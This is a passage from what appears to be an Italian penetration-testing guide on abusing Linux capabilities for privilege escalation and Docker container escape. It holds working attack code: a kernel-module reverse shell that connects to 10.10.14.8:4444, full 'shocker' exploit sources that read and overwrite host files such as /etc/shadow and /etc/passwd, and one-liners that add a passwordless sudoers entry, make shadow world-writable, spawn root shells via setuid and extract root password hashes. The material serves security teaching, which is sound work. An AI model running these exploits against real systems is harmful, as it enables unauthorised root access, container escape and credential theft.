2. Trova uno **shellcode** per l’architettura ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Trova un **programma** per **iniettare** lo **shellcode** nella memoria di un processo ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Modifica** lo **shellcode** nel programma e **compilalo** `gcc inject.c -o inject`
5. **Iniettalo** e ottieni la tua **shell**: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** consente a un processo di **caricare e scaricare moduli del kernel (chiamate di sistema `init_module(2)`, `finit_module(2)` e `delete_module(2)`)**, offrendo accesso diretto alle operazioni fondamentali del kernel. Questa funzionalità comporta gravi rischi per la sicurezza, poiché il caricamento di un modulo può modificare il comportamento del kernel e compromettere i confini di isolamento.<sup>[[6]](#references)[[14]](#references)</sup>
In un normale container Linux con root, il bersaglio è il **kernel condiviso dell’host** e si tratta quindi di un’evasione diretta. La funzionalità deve essere effettiva nello spazio dei nomi utente iniziale, poiché il caricamento dei moduli non è isolato tramite namespace. Un runtime con kernel in userspace o isolato tramite VM, come gVisor, Kata o Hyper-V, modifica il confine del kernel raggiungibile. Il caricamento dei moduli può comunque essere bloccato da `modules_disabled`, dal kernel lockdown, dall’obbligo di firma, da seccomp o da un LSM.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Nell’esempio seguente, il binario **`python`** dispone di questa funzionalità.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Per impostazione predefinita, il comando **`modprobe`** cerca l’elenco delle dipendenze e i file di mappatura nella directory **`/lib/modules/$(uname -r)`**.\
Per sfruttare questa possibilità, creiamo una cartella **lib/modules** falsa:

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Quindi, **compila il modulo del kernel (puoi trovare due esempi qui sotto) e copialo** in questa cartella:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Infine, esegui il codice Python necessario per caricare questo modulo del kernel:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Secondo esempio con un binario**

Nell’esempio seguente, il binario **`kmod`** dispone di questa funzionalità.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Ciò significa che è possibile usare il comando **`insmod`** per inserire un modulo del kernel. Segui l'esempio qui sotto per ottenere una **shell inversa** sfruttando questo privilegio.

**Esempio con ambiente (evasione da Docker)**

Puoi verificare le capability abilitate all'interno del container Docker usando:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Nell'output precedente puoi vedere che la capability **SYS_MODULE** è abilitata.<sup>[[14]](#references)</sup>

**Crea** il **modulo del kernel** che eseguirà una shell inversa e il **Makefile** per **compilarlo** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Il carattere vuoto prima di ogni parola make nel Makefile **deve essere una tabulazione, non spazi**!

Esegui `make` per compilarlo.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Infine, avvia `nc` in una shell e **carica il modulo** da un'altra: riceverai la shell nel processo nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Il codice di questa tecnica è stato copiato dal laboratorio «Abusing SYS_MODULE Capability» di** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Un altro esempio di questa tecnica è disponibile in [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) consente a un processo di **ignorare i permessi di lettura dei file e i permessi di lettura ed esecuzione delle directory**. Inoltre, autorizza `open_by_handle_at(2)`, che interpreta un handle di file valido rispetto a un descrittore di file di mount per lo stesso filesystem montato. Non rende automaticamente accessibili tutti i file al di fuori dello spazio dei nomi dei mount del processo. Per evadere tramite un handle di file servono anche un riferimento a un filesystem pertinente per l'host, handle validi o individuabili, un filesystem e una disposizione dello storage compatibili, e l'assenza di blocchi da parte del runtime o dell'LSM. La tecnica storica «Shocker» di Docker ha dimostrato una combinazione di questo tipo in configurazioni vulnerabili, come analizzato [qui](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Ciò significa che puoi ignorare i controlli dei permessi di lettura dei file e i controlli dei permessi di lettura/esecuzione delle directory**.<sup>[[14]](#references)</sup>

Per un **eseguibile personalizzato** dotato di questa capability, esamina cosa legge e cosa restituisce al chiamante. Un'utilità di scansione dei file che accetta un percorso protetto e una lunghezza del prefisso scelti dal chiamante, quindi rivela il digest completo di quel prefisso, può fungere da oracolo di lettura dei file: dopo aver recuperato i primi `n-1` byte, confronta i digest candidati per ciascun possibile byte successivo con il digest dell'utilità per la lunghezza `n`. Questo non dipende dalla ricerca di una collisione crittografica né specificamente da MD5; dipende da query ripetute con lunghezza scelta e da digest visibili e deterministici. Un digest dell'intero file, senza controllo del prefisso, non consente di ottenere lo stesso risultato. Verifica che il chiamante possa eseguire l'utilità, che la capability del file diventi effettiva, che il percorso scelto sia raggiungibile nel suo spazio dei nomi dei mount e che il comportamento di input/output sia realmente presente. Non eseguire un'utilità privilegiata sconosciuta solo per verificarlo durante un'enumerazione passiva.

**Esempio con un binario**

Il binario può leggere i file accessibili nei propri namespace. Quindi, se un file come `tar` dispone di questa capability, può leggere il file shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Esempio con il binario2**

In questo caso, supponiamo che il binario **`python`** disponga di questa capability. Per elencare i file nella root, si può eseguire:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

Per leggere un file, invece, si può eseguire:

```python
print(open("/etc/shadow", "r").read())
```

**Esempio nell'ambiente (evasione del container Docker)**

Puoi verificare le capability abilitate all'interno del container Docker con `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Nell'output precedente si può vedere che la capability **DAC_READ_SEARCH** è abilitata. Questa aggira i controlli DAC di lettura e ricerca e consente `open_by_handle_at(2)`; di per sé, non è una capability di debug dei processi.<sup>[[14]](#references)</sup>

Puoi scoprire come funziona il seguente exploit in [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), ma in breve, **CAP_DAC_READ_SEARCH** consente di attraversare il file system senza controlli dei permessi e di usare `open_by_handle_at(2)`; ciò può esporre file aperti da altri processi quando i namespace e i mount pertinenti sono raggiungibili.<sup>[[13]](#references)[[14]](#references)</sup>

L'exploit originale che sfrutta questi permessi per leggere file dall'host è disponibile qui: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); quello che segue è una **versione modificata che consente di passare il file da leggere come primo argomento e di riversarne il contenuto in un file**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> L'exploit deve trovare un puntatore a qualcosa montato sull'host. L'exploit originale usava il file /.dockerinit, mentre questa versione modificata usa /etc/hostname. Se l'exploit non funziona, potrebbe essere necessario impostare un file diverso. Per trovare un file montato sull'host, basta eseguire il comando mount:

![CAP SYS MODULE - CAP DAC READ SEARCH: l'exploit deve trovare un puntatore a qualcosa montato sull'host. L'exploit originale usava il file /.dockerinit, mentre questa versione modificata usa...](<../../images/image (407) (1).png>)

**Il codice di questa tecnica è stato copiato dal laboratorio «Abusing DAC_READ_SEARCH Capability» di** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Questa capability aggira i controlli dei permessi di lettura e scrittura dei file e la maggior parte dei controlli di esecuzione**; per eseguire un file normale deve comunque essere impostato almeno un bit di esecuzione. Non supera i vincoli di un mount in sola lettura, uno stato immutabile o un diniego LSM.<sup>[[14]](#references)</sup>

Cerca file che diventano leggibili o scrivibili grazie all'appartenenza a un gruppo privilegiato; i bersagli utili dipendono dalla proprietà e dai bit di modalità del sistema bersaglio.<sup>[[14]](#references)</sup>

**Esempio con un binario**

In questo esempio vim dispone di questa capability, quindi puoi modificare qualsiasi file, come _passwd_, _sudoers_ o _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Esempio con il binario 2**

In questo esempio, il binario **`python`** dispone di questa capability. Puoi usare Python per sovrascrivere qualsiasi file:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Esempio con ambiente + CAP_DAC_READ_SEARCH (evasione del container Docker)**

`CAP_DAC_READ_SEARCH` consente di usare `open_by_handle_at(2)`, ma **non** aggira i controlli dei permessi di scrittura. Per scrivere tramite un handle risolto è inoltre necessario che il processo disponga dell'accesso in scrittura in base al proprio UID/GID effettivo del file system o alle ACL, oppure di `CAP_DAC_OVERRIDE`. Anche il riferimento al file system pertinente dell'host, gli handle supportati, il mount scrivibile e le policy del runtime/LSM devono consentire l'operazione. Controlla le capability effettive e l’identità; nessuna delle due, da sola, dimostra che una destinazione sull’host sia scrivibile. Vedi [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) e [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Per prima cosa, leggi la sezione precedente che [**sfrutta la capability DAC_READ_SEARCH per leggere file arbitrari**](linux-capabilities.md#cap_dac_read_search) dell’host e **compila** l’exploit.\
Questo esempio storico tenta di aprire un file individuato con `O_RDWR`; l’operazione riesce solo se sono soddisfatte le condizioni precedenti relative al filesystem e ai permessi di scrittura:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Per evadere dal container Docker, potresti **scaricare** dall’host i file `/etc/shadow` e `/etc/passwd`, **aggiungervi** un **nuovo utente**, e usare **`shocker_write`** per sovrascriverli. Poi, **accedere** tramite **ssh**.

**Il codice di questa tecnica è stato copiato dal laboratorio «Abusing DAC_OVERRIDE Capability» di** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Questa capability consente a un processo di modificare la proprietà dei file**.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Supponiamo che il binario **`python`** disponga di questa capability; puoi modificare il proprietario di un file come **`shadow`** e poi sfruttare l’accesso ottenuto per modificarlo, se gli altri permessi lo consentono:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Oppure, con il binario **`ruby`** dotato di questa capability:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Questa capability aggira i controlli sulla proprietà per molte operazioni sui file, inclusa la modifica dei permessi**.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Se Python dispone di questa capability, puoi modificare i permessi del file shadow, **cambiare la password di root** ed elevare i privilegi:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Questa capability consente a un processo di modificare il proprio user ID effettivo, nel rispetto delle regole sulle credenziali e sulle capability applicate dal kernel**.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Se Python dispone di questa **capability**, puoi sfruttarla facilmente per elevare i privilegi a root:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Un altro metodo:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Per un eseguibile **personalizzato** con `CAP_SETUID` effettiva, esamina il percorso del codice raggiungibile invece di presumere che la sola capability conceda una shell. Il testo controllato dal chiamante passato come *stringa di formato* a [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) può esporre o alterare la memoria del processo; una transizione di privilegi utile dipende comunque da una chiamata vulnerabile, da un input controllabile e da un’azione successiva a `setuid(0)`. Se tale azione avvia un programma ausiliario esterno indicandolo per nome, verifica l’identità effettiva al momento dell’avvio, il valore reale di `PATH` e se una directory precedente nell’ordine di ricerca è scrivibile e attraversabile dal chiamante. Una capability di file inefficace, `no_new_privs`, un percorso fisso e attendibile per il programma ausiliario o un ramo irraggiungibile cambiano il risultato. Esamina il binario o il codice sorgente disponibile offline; durante la normale ricognizione, non eseguire un programma ausiliario sospetto con privilegi elevati.

## CAP_SETGID

**Questa capability consente a un processo di modificare il proprio group ID effettivo, nel rispetto delle regole sulle credenziali e sulle capability applicate dal kernel**.<sup>[[14]](#references)</sup>

Ci sono molti file che puoi **sovrascrivere per aumentare i privilegi,** [**puoi trovare spunti qui**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Esempio con un binario**

In questo caso, dovresti cercare file interessanti leggibili da un gruppo, perché puoi impersonare qualsiasi gruppo:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Una volta trovato un file che puoi sfruttare (leggendolo o scrivendoci) per aumentare i privilegi, puoi **ottenere una shell impersonando il gruppo interessante** con:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

In questo caso è stato impersonato il gruppo shadow, quindi puoi leggere il file `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Catena combinata: CAP_SETGID + CAP_CHOWN

Quando entrambe le capability sono disponibili nello stesso helper, una catena pratica è:

1. Imposta EGID su `shadow` (o su un altro gruppo privilegiato).
2. Usa `chown` su `/etc/shadow` per impostare il tuo UID mantenendo il gruppo `shadow`.
3. Leggi l'hash di destinazione e craccalo/effettua un pivot.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

In questo modo non è necessario ottenere direttamente i privilegi di root ed è spesso sufficiente per effettuare un pivot sfruttando il riutilizzo delle credenziali.

Se **docker** è installato, potresti **impersonare** il **gruppo docker** e sfruttarlo per comunicare con il [**socket Docker** e aumentare i privilegi](#writable-docker-socket).

## CAP_SETFCAP

**Questa capability consente a un processo di impostare le capability dei file**.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Se Python dispone di questa **capability**, puoi sfruttarla molto facilmente per aumentare i privilegi fino a root:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Un nuovo insieme di capability scritto su un file sostituisce quello precedente; se poi l'helper viene eseguito disponendo solo delle nuove capability, potrebbe non conservare più `CAP_SETFCAP` per aggiornare un altro file.<sup>[[14]](#references)[[25]](#references)</sup>

Una volta ottenuta la [capability SETUID](linux-capabilities.md#cap_setuid), puoi consultare la relativa sezione per scoprire come aumentare i privilegi.

**Esempio con ambiente (evasione da Docker)**

L'insieme predefinito documentato delle capability di Docker include **CAP_SETFCAP**, ma l'insieme effettivo dipende dalla configurazione del runtime.<sup>[[19]](#references)</sup>
Puoi esaminare le capability del processo con:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Questa capability consente di scrivere le capability dei file, ma da sola non concede tali capability al processo corrente né aggira le regole applicate all'esecuzione del file, relative al file stesso, al bounding set e agli spazi dei nomi.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Le capability consentite del file sono limitate dal bounding set delle capability del processo; inoltre, il bit effective del file determina se l'insieme consentito del file viene trasferito nell'insieme effective del processo. Ecco perché aggiungere capability a un file non rende automaticamente utilizzabile ogni capability richiesta al momento dell'esecuzione.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) fornisce diverse operazioni sensibili, tra cui l'accesso a `/dev/mem`, `/dev/kmem` o `/proc/kcore`, la modifica di `mmap_min_addr`, l'accesso alle chiamate di sistema `ioperm(2)` e `iopl(2)` e a vari comandi per i dischi. Anche l'ioctl(2) `FIBMAP ioctl(2)` è abilitato da questa capability, e in [passato](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html) ha causato problemi. Come indicato nella pagina man, consente inoltre al titolare di eseguire una serie di operazioni specifiche del dispositivo su altri dispositivi.<sup>[[14]](#references)</sup>

Può essere utile per l'**escalation dei privilegi** e per l'**evasione da Docker**.<sup>[[14]](#references)</sup>

La capability, da sola, non espone un'interfaccia utile. Per evadere dal container serve inoltre un dispositivo o una risorsa host accessibile, i permessi del device cgroup e del filesystem e una tecnica specifica per l'hardware e il kernel. Restrizioni rigorose su `/dev/mem`, il kernel lockdown, la virtualizzazione, seccomp e le policy LSM eliminano spesso i percorsi generici. Verifica prima la capability e l'esposizione:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Se `/dev/mem` è l'interfaccia autorizzata, un laboratorio temporaneo può dimostrare la divulgazione di memoria dei nodi oltre i confini leggendo e calcolando l'hash di un intervallo selezionato dalla mappa hardware di quel laboratorio:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Non indovinare l'intervallo: la lettura di alcune regioni MMIO può avere effetti collaterali e un indirizzo valido su una piattaforma può controllare l'hardware o la memoria del kernel su un'altra. La modifica della memoria del kernel o il controllo dei dispositivi richiedono una prova approvata e specifica per la piattaforma; non esiste un esempio universale di scrittura raw sicuro.

## CAP_KILL

